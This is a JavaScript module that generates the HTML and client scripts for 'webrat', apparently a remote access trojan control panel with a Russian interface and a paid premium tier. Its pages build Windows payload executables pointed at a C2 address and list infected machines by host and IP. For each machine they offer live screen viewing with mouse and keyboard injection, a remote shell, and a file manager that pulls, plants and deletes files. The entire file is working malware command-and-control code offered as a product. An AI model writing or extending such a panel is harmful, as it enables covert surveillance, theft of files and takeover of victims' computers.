'use strict';

const esc = (s) => String(s).replace(/[&<>"']/g, (c) => ({
  '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
}[c]));

const extra = `
.row:hover{background:#141414}
td a{color:#e8e8e8;text-decoration:none}
.sh{background:#0b0b0b;border:1px solid #1e1e1e;border-radius:8px;padding:10px;font:12px/1.5 "JetBrains Mono",monospace;color:#bbb;min-height:180px;white-space:pre-wrap;word-break:break-all;max-height:52vh;overflow:auto}
.sh-in{display:flex;gap:8px;margin-top:8px}
.sh-in input{flex:1}
.shot{width:100%;height:100%;object-fit:contain;display:block;cursor:crosshair}
#stage:fullscreen{background:#000;display:flex;align-items:center;justify-content:center}
#stage:fullscreen .shot{max-height:100vh}
`;

const head = (title) => `<!doctype html><html lang="ru"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="color-scheme" content="dark"><title>${esc(title)}</title>
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600&family=JetBrains+Mono:wght@400;500;700&display=swap" rel="stylesheet">
<link rel="stylesheet" href="/style.css"><style>${extra}</style></head>`;

function authPage(mode, error) {
  const reg = mode === 'register';
  return head(reg ? 'регистрация' : 'вход') + `<body><div class="auth">
<form class="card" method="post" action="/api/${reg ? 'register' : 'login'}">
  <div class="auth-logo">webrat</div>
  <div class="auth-sub">${reg ? 'создание аккаунта' : 'вход в панель'}</div>
  ${error ? `<div class="err">${esc(error)}</div>` : ''}
  <label class="fld"><span>логин</span><input name="login" required minlength="3" maxlength="32" autocomplete="username"></label>
  <label class="fld"><span>пароль</span><input name="password" type="password" required minlength="4" autocomplete="${reg ? 'new-password' : 'current-password'}"></label>
  <button class="btn pri wide">${reg ? 'зарегистрироваться' : 'войти'}</button>
  <div class="alt">${reg ? 'есть аккаунт — <a href="/login">войти</a>' : 'нет аккаунта — <a href="/register">создать</a>'}</div>
</form></div></body></html>`;
}

function sidebar(user, active) {
  const item = (key, label, href, count) =>
    `<a class="nav-item${active === key ? ' active' : ''}" href="${href}">${label}${count !== undefined ? `<i>${count}</i>` : ''}</a>`;
  return `<aside><div class="logo">webrat<span>panel v0.4</span></div><nav>
${item('clients', 'клиенты', '/app')}
${item('builder', 'builder', '/app/builder')}
${item('settings', 'настройки', '/app/settings')}
</nav><div class="side-foot">${esc(user.login)}<br>премиум: ${user.premium ? 'активен' : 'нет'}</div></aside>`;
}

function clientSidebar(user, c, tab) {
  const item = (key, label, href) =>
    `<a class="nav-item${tab === key ? ' active' : ''}" href="${href}">${label}</a>`;
  const href = `/app/client/${encodeURIComponent(c.id)}`;
  return `<aside><div class="logo">${esc(c.host)}<span>${c.status === 'on' ? 'online' : 'offline'}</span></div><nav>
<a class="nav-item back" href="/app"><span class="arrow">←</span>back</a>
${item('rd', 'экран', href)}
${item('fm', 'файлы', href + '?tab=fm')}
${item('sh', 'shell', href + '?tab=sh')}
</nav><div class="side-foot">${esc(user.login)}<br>${esc(c.ip)}</div></aside>`;
}

function paywall() {
  return `<div class="gate"><form class="card" method="post" action="/api/activate">
<div class="auth-logo">премиум</div>
<div class="auth-sub">панель работает по ключу</div>
<p class="gate-text">Магазин ещё не подключён. Введи ключ активации — доступ откроется сразу.</p>
<label class="fld"><span>ключ активации</span><input name="key" placeholder="xxxx" autocomplete="off" autofocus></label>
<button class="btn pri wide">активировать</button>
<button class="btn wide" type="button" disabled style="margin-top:6px">купить — скоро</button>
</form></div>`;
}

function appPage(user, clients) {
  const online = clients.filter((c) => c.status === 'on').length;

  const rows = clients.map((c) => `<tr class="row">
<td><a href="/app/client/${encodeURIComponent(c.id)}">${esc(c.host)}</a></td>
<td>${esc(c.os)}</td><td>${esc(c.ip)}</td><td>${esc(c.tag || '—')}</td>
<td><span class="pill"><i class="dot ${c.status === 'on' ? 'on' : ''}"></i>${c.status === 'on' ? 'online' : 'offline'}</span></td>
<td><button class="mini" onclick="kill('${esc(c.id)}')">убить</button></td></tr>`).join('');

  const body = clients.length
    ? `<table><thead><tr><th>host</th><th>os</th><th>ip</th><th>тег</th><th>статус</th><th></th></tr></thead><tbody>${rows}</tbody></table>`
    : `<div class="empty"><div class="empty-i">0</div><h3>клиентов нет</h3>
<p>Собери exe в разделе builder и запусти на машине — она появится здесь.</p>
<a class="btn" href="/app/builder">открыть builder</a></div>`;

  return head('клиенты') + `<body><div class="app">${sidebar(user, 'clients')}<main>
<header class="top"><input class="search" placeholder="поиск по host / ip / тегу">
<span class="pill"><i class="dot ${online ? 'on' : ''}"></i>${online} online</span></header>
<div class="content">
<div class="bar"><h2>userlist / ${clients.length}</h2><button class="btn" onclick="location.reload()">обновить</button></div>
${body}</div></main></div>${user.premium ? '' : paywall()}
<script>
async function kill(id) {
  if (!confirm('отключить клиента?')) return;
  await fetch('/api/clients/' + encodeURIComponent(id) + '/kill', { method: 'POST' });
  location.reload();
}
</script></body></html>`;
}

function builderPage(user, host) {
  const c2 = host;
  return head('builder') + `<body><div class="app">${sidebar(user, 'builder')}<main>
<header class="top"><span class="pill">сборка .exe</span></header>
<div class="content">
<div class="bar"><h2>builder</h2><button class="btn pri" id="go">собрать</button></div>
<div class="builder">
  <div class="card">
    <h3>параметры сборки</h3>
    <label class="fld"><span>имя сборки</span><input id="name" type="text" value="build_001"></label>
    <label class="fld"><span>тег / группа</span><input id="tag" type="text" value="default"></label>
    <label class="fld"><span>c2 адрес</span><input id="c2" type="text" value="${esc(c2)}"></label>
    <div class="out" style="margin-top:12px">go · windows/amd64 · один файл, зависимостей нет</div>
  </div>
  <div class="card">
    <h3>результат</h3>
    <div class="out" id="out">статус: <b>ожидание</b><br>файл: —<br>размер: —</div>
    <a class="btn pri wide" id="dl" style="margin-top:10px;display:none">скачать exe</a>
  </div>
</div></div></main></div>${user.premium ? '' : paywall()}
<script>
const out = document.getElementById('out');
const clean = (s) => String(s).replace(/[&<>"]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));

document.getElementById('go').onclick = async () => {
  out.innerHTML = 'статус: <b>компиляция…</b><br>это занимает до минуты';
  const r = await fetch('/api/build', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({
      name: document.getElementById('name').value,
      tag: document.getElementById('tag').value,
      c2: document.getElementById('c2').value
    })
  });
  const j = await r.json().catch(() => ({}));
  if (!r.ok) {
    out.innerHTML = 'статус: <b>ошибка</b><br>' + clean(j.error || r.status);
    return;
  }
  out.innerHTML = 'статус: <b>готово</b><br>файл: ' + clean(j.file) + '<br>размер: ' + (j.size / 1048576).toFixed(2) + ' мб';
  const dl = document.getElementById('dl');
  dl.href = j.url;
  dl.style.display = 'block';
};
</script></body></html>`;
}

function settingsPage(user, error, ok) {
  return head('настройки') + `<body><div class="app">${sidebar(user, 'settings')}<main>
<header class="top"><span class="pill">аккаунт</span></header>
<div class="content">
<div class="bar"><h2>подписка</h2></div>
<div class="card" style="max-width:420px">
  <h3>премиум</h3>
  <div class="out">статус: <b>${user.premium ? 'активен' : 'не активирован'}</b></div>
  ${error ? `<div class="err" style="margin-top:10px">${esc(error)}</div>` : ''}
  ${ok ? `<div class="ok" style="margin-top:10px">${esc(ok)}</div>` : ''}
  <form method="post" action="/api/activate" style="margin-top:12px">
    <label class="fld"><span>ключ активации</span><input name="key" placeholder="xxxx" autocomplete="off"></label>
    <button class="btn pri wide">активировать</button>
  </form>
</div>
<div class="bar" style="margin-top:22px"><h2>сессия</h2></div>
<div class="card" style="max-width:420px">
  <h3>${esc(user.login)}</h3>
  <div class="out">роль: <b>${esc(user.role || 'user')}</b></div>
  <form method="post" action="/api/logout" style="margin-top:12px">
    <button class="btn wide">выйти из аккаунта</button>
  </form>
</div>
</div></main></div>${user.premium ? '' : paywall()}</body></html>`;
}

// ---- категории иконок файлов ----

const CAT = [
  [['exe', 'msi', 'bat', 'cmd', 'com', 'scr', 'ps1', 'sh', 'vbs'], '#4da3ff', 'EXE'],
  [['zip', 'rar', '7z', 'tar', 'gz', 'bz2', 'xz', 'iso', 'cab'], '#c084fc', 'ZIP'],
  [['png', 'jpg', 'jpeg', 'gif', 'bmp', 'webp', 'svg', 'ico', 'tif', 'tiff', 'psd'], '#4ade80', 'IMG'],
  [['mp4', 'mkv', 'avi', 'mov', 'wmv', 'webm', 'flv', 'mpg', 'mpeg', 'm4v'], '#f472b6', 'VID'],
  [['mp3', 'wav', 'flac', 'ogg', 'm4a', 'aac', 'wma', 'opus'], '#fb923c', 'SND'],
  [['js', 'ts', 'jsx', 'tsx', 'json', 'html', 'css', 'scss', 'go', 'py', 'c', 'cpp', 'h', 'hpp', 'java', 'php', 'rs', 'cs', 'sql', 'xml', 'yml', 'yaml', 'toml'], '#38bdf8', 'SRC'],
  [['pdf'], '#ef4444', 'PDF'],
  [['doc', 'docx', 'rtf', 'odt', 'pages'], '#60a5fa', 'DOC'],
  [['xls', 'xlsx', 'csv', 'ods'], '#34d399', 'XLS'],
  [['ppt', 'pptx', 'odp'], '#fb7185', 'PPT'],
  [['txt', 'log', 'md', 'ini', 'cfg', 'conf', 'reg', 'env'], '#94a3b8', 'TXT'],
  [['dll', 'sys', 'ocx', 'drv', 'lib', 'so'], '#8b98a6', 'DLL']
];

function clientPage(user, c, tab) {
  const rd = `<div class="rd-bar">
<button class="btn pri" id="play">старт</button>
<select id="q"><option value="2">эконом</option><option value="1">нативно</option></select>
<span class="pill" id="fps">0 fps</span>
<button class="btn" id="full">полный экран</button></div>
<div class="rd" id="stage"><img class="shot" id="scr" alt="" style="display:none">
<div class="rd-ph" id="ph">нажми «старт»<br><span>${esc(c.os)} · ${esc(c.ip)}</span></div></div>
<input id="keys" class="search" style="width:100%;margin-top:10px" placeholder="клик по экрану — мышь, правый клик — правый клик, фокус в это поле — клавиатура">`;

  const fm = `<div class="fm-path"><button class="btn" id="up">↑</button><input id="path" value="C:\\Users" placeholder="C:\\"><button class="btn" id="go">перейти</button></div>
<div id="list" class="fm-list">загрузка…</div>
<div id="menu" class="ctx" hidden></div>
<input id="file" type="file" multiple hidden>`;

  const sh = `<div class="sh" id="out">готов</div>
<div class="sh-in"><input id="cmd" placeholder="whoami"><button class="btn pri" id="run">выполнить</button></div>`;

  return head(c.host) + `<body><div class="app">${clientSidebar(user, c, tab)}<main>
<header class="top">
<span class="pill"><i class="dot ${c.status === 'on' ? 'on' : ''}"></i>${esc(c.host)}</span>
<span class="pill">${esc(c.user)}</span><span class="pill">${esc(c.ip)}</span><span class="pill">${esc(c.tag || '—')}</span></header>
<div class="content">${tab === 'fm' ? fm : tab === 'sh' ? sh : rd}</div></main></div>${user.premium ? '' : paywall()}
<script>
const ID = ${JSON.stringify(c.id)};
const online = ${c.status === 'on'};
const api = (p) => '/api/clients/' + encodeURIComponent(ID) + p;

async function cmd(type, arg, data) {
  if (!online) return { ok: false, data: 'клиент офлайн' };
  const r = await fetch(api('/cmd'), {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ type, arg, data })
  });
  return r.json().catch(() => ({ ok: false, data: 'ошибка сети' }));
}

async function input(ev) {
  if (!online) return;
  await fetch(api('/input'), {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(ev)
  }).catch(() => {});
}

const CAT = ${JSON.stringify(CAT)};

function fmIconJs(name, dir) {
  if (dir) return '<svg viewBox="0 0 16 16" class="fm-svg" style="color:#c8a53c"><path d="M1.4 3.3h4.4l1.4 1.9h7.4v7.6H1.4z" fill="currentColor"/></svg>';
  const i = name.lastIndexOf('.');
  const ext = i > 0 ? name.slice(i + 1).toLowerCase() : '';
  let color = '#7a7a7a', label = ext ? 'FILE' : 'BIN';
  for (const [exts, col, lab] of CAT) if (exts.includes(ext)) { color = col; label = lab; break; }
  return '<svg viewBox="0 0 16 16" class="fm-svg" style="color:' + color + '">'
    + '<rect x="1.6" y="1.2" width="12.8" height="13.6" rx="2" fill="currentColor"/>'
    + '<text x="8" y="11.2" text-anchor="middle" font-size="5.6" font-family="JetBrains Mono,monospace" font-weight="700" fill="#08090a">' + label + '</text></svg>';
}
${tab === 'rd' ? `
const scr = document.getElementById('scr');
const ph = document.getElementById('ph');
const fpsEl = document.getElementById('fps');
const playBtn = document.getElementById('play');
const q = document.getElementById('q');
const keys = document.getElementById('keys');
let live = false, statT = null;

function setLive(on) {
  if (on === live) return;
  live = on;
  playBtn.textContent = on ? 'стоп' : 'старт';
  playBtn.classList.toggle('pri', !on);
  if (on) {
    ph.style.display = 'none';
    scr.style.display = 'block';
    scr.src = api('/mjpeg?scale=' + q.value + '&t=' + Date.now());
    statT = setInterval(async () => {
      const r = await fetch(api('/stats')).then((x) => x.json()).catch(() => null);
      if (r) fpsEl.textContent = (r.fps || 0) + ' fps';
    }, 1000);
  } else {
    clearInterval(statT);
    scr.removeAttribute('src');
    scr.style.display = 'none';
    ph.style.display = '';
    fpsEl.textContent = '0 fps';
    fetch(api('/stream'), {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ on: false })
    }).catch(() => {});
  }
}

playBtn.onclick = () => setLive(!live);

q.onchange = () => { if (live) { setLive(false); setTimeout(() => setLive(true), 150); } };

scr.onerror = () => {
  if (!live) return;
  setTimeout(() => { if (live) scr.src = api('/mjpeg?scale=' + q.value + '&t=' + Date.now()); }, 600);
};

scr.onclick = (e) => {
  const r = scr.getBoundingClientRect();
  input({ type: 'click', x: (e.clientX - r.left) / r.width, y: (e.clientY - r.top) / r.height });
  keys.focus();
};

scr.oncontextmenu = (e) => {
  e.preventDefault();
  const r = scr.getBoundingClientRect();
  input({ type: 'rclick', x: (e.clientX - r.left) / r.width, y: (e.clientY - r.top) / r.height });
};

scr.onmousemove = (e) => {
  const r = scr.getBoundingClientRect();
  input({ type: 'move', x: (e.clientX - r.left) / r.width, y: (e.clientY - r.top) / r.height });
};

keys.onkeydown = (e) => {
  e.preventDefault();
  if (e.key.length === 1) input({ type: 'text', text: e.key });
  else input({ type: 'key', key: e.key });
};

document.getElementById('full').onclick = () => {
  if (document.fullscreenElement) document.exitFullscreen();
  else document.getElementById('stage').requestFullscreen();
};

window.addEventListener('beforeunload', () => {
  if (live) navigator.sendBeacon(api('/stream'), new Blob([JSON.stringify({ on: false })], { type: 'application/json' }));
});` : ''}
${tab === 'sh' ? `
const shOut = document.getElementById('out');
const shInput = document.getElementById('cmd');

async function run() {
  const c = shInput.value.trim();
  if (!c) return;
  shOut.textContent += '\\n> ' + c + '\\n';
  shInput.value = '';
  const j = await cmd('shell', c);
  shOut.textContent += (j.data || '') + '\\n';
  shOut.scrollTop = shOut.scrollHeight;
}

document.getElementById('run').onclick = run;
shInput.addEventListener('keydown', (e) => { if (e.key === 'Enter') run(); });` : ''}
${tab === 'fm' ? `
const pathIn = document.getElementById('path');
const list = document.getElementById('list');
const menu = document.getElementById('menu');
const picker = document.getElementById('file');
let cur = pathIn.value;
let sel = null;

const trimSlash = (s) => s.replace(/[\\\\/]+$/, '');
function join(base, name) {
  if (name === '..') return base.replace(/[\\\\/][^\\\\/]*$/, '') || 'C:\\\\';
  return trimSlash(base) + '\\\\' + name;
}
const full = (name) => join(cur, name);
const kb = (n) => n < 1024 ? n + ' б' : n < 1048576 ? Math.round(n / 1024) + ' кб' : (n / 1048576).toFixed(1) + ' мб';

function closeMenu() { menu.hidden = true; }

function openMenu(x, y, it) {
  menu.innerHTML = '';
  const add = (label, fn, dg) => {
    const b = document.createElement('button');
    b.className = 'ctx-i' + (dg ? ' dg' : '');
    b.textContent = label;
    b.onclick = (e) => { e.stopPropagation(); closeMenu(); fn(); };
    menu.appendChild(b);
  };
  if (it) {
    if (it.dir) add('открыть', () => load(full(it.name)));
    else add('скачать файл', () => download(it));
    add('переименовать', () => rename(it));
    add('копировать путь', () => navigator.clipboard.writeText(full(it.name)).catch(() => {}));
    if (!it.dir) add('свойства', () => alert(it.name + '\\n' + kb(it.size) + '\\n' + new Date(it.mtime).toLocaleString()));
    add('удалить', () => del(it), true);
  } else {
    add('создать', create);
    add('загрузить файлы', () => picker.click());
    add('обновить', () => load(cur));
    add('вверх', () => load(join(cur, '..')));
  }
  menu.hidden = false;
  menu.style.left = Math.min(x, innerWidth - menu.offsetWidth - 8) + 'px';
  menu.style.top = Math.min(y, innerHeight - menu.offsetHeight - 8) + 'px';
}

async function download(it) {
  const r = await fetch(api('/file?path=' + encodeURIComponent(full(it.name))));
  if (!r.ok) {
    const j = await r.json().catch(() => ({}));
    return alert(j.error || 'не удалось скачать');
  }
  const blob = await r.blob();
  const a = document.createElement('a');
  const u = URL.createObjectURL(blob);
  a.href = u;
  a.download = it.name;
  document.body.appendChild(a);
  a.click();
  a.remove();
  setTimeout(() => URL.revokeObjectURL(u), 5000);
}

async function create() {
  const raw = prompt('создать: имя файла (123.txt) или папки (новая/)', '123.txt');
  if (!raw) return;
  const name = raw.replace(/[\\\\/]+$/, '');
  if (!name) return;
  const isDir = /[\\\\/]$/.test(raw) || !name.includes('.');
  const j = isDir ? await cmd('mkdir', full(name)) : await cmd('touch', full(name));
  if (!j.ok) alert(j.data || 'ошибка');
  load(cur);
}

async function rename(it) {
  const n = prompt('новое имя', it.name);
  if (!n || n === it.name) return;
  const j = await cmd('mv', full(it.name), join(cur, n));
  if (!j.ok) alert(j.data || 'ошибка');
  load(cur);
}

async function del(it) {
  if (!confirm('удалить «' + it.name + '»?')) return;
  const j = await cmd('rm', full(it.name));
  if (!j.ok) alert(j.data || 'ошибка');
  load(cur);
}

async function load(p) {
  cur = p;
  pathIn.value = p;
  sel = null;
  list.textContent = 'загрузка…';
  const r = await fetch(api('/files?path=' + encodeURIComponent(p)));
  const j = await r.json().catch(() => ({ ok: false, error: 'ошибка сети' }));
  list.innerHTML = '';
  if (!j.ok) { list.textContent = j.error || 'не удалось прочитать'; return; }

  if (j.items.length === 0) {
    const e = document.createElement('div');
    e.className = 'fm-empty';
    e.textContent = 'папка пуста';
    list.appendChild(e);
  }

  for (const it of j.items) {
    const row = document.createElement('div');
    row.className = 'fm-row';

    const ico = document.createElement('span');
    ico.className = 'fm-ico';
    ico.innerHTML = fmIconJs(it.name, it.dir);

    const nm = document.createElement('span');
    nm.className = 'fm-name';
    nm.textContent = it.name;

    const sz = document.createElement('span');
    sz.className = 'fm-size';
    sz.textContent = it.dir ? '' : kb(it.size);

    const tm = document.createElement('span');
    tm.className = 'fm-time';
    tm.textContent = new Date(it.mtime).toLocaleDateString();

    row.append(ico, nm, sz, tm);

    row.onclick = () => {
      if (sel) sel.classList.remove('sel');
      sel = row;
      row.classList.add('sel');
    };
    row.ondblclick = () => {
      if (it.dir) load(full(it.name));
      else download(it);
    };
    row.oncontextmenu = (e) => {
      e.preventDefault();
      row.click();
      openMenu(e.clientX, e.clientY, it);
    };

    list.appendChild(row);
  }
}

list.oncontextmenu = (e) => {
  if (e.target.closest('.fm-row')) return;
  e.preventDefault();
  openMenu(e.clientX, e.clientY, null);
};

document.addEventListener('click', (e) => { if (!menu.contains(e.target)) closeMenu(); });
document.addEventListener('keydown', (e) => { if (e.key === 'Escape') closeMenu(); });

picker.onchange = async () => {
  const files = picker.files;
  if (!files.length) return;
  for (const f of files) {
    await fetch(api('/file?path=' + encodeURIComponent(join(cur, f.name))), { method: 'POST', body: f });
  }
  picker.value = '';
  load(cur);
};

document.getElementById('go').onclick = () => load(pathIn.value);
document.getElementById('up').onclick = () => load(join(cur, '..'));
pathIn.onkeydown = (e) => { if (e.key === 'Enter') load(pathIn.value); };

load(cur);` : ''}
</script></body></html>`;
}

module.exports = { authPage, appPage, builderPage, settingsPage, clientPage };
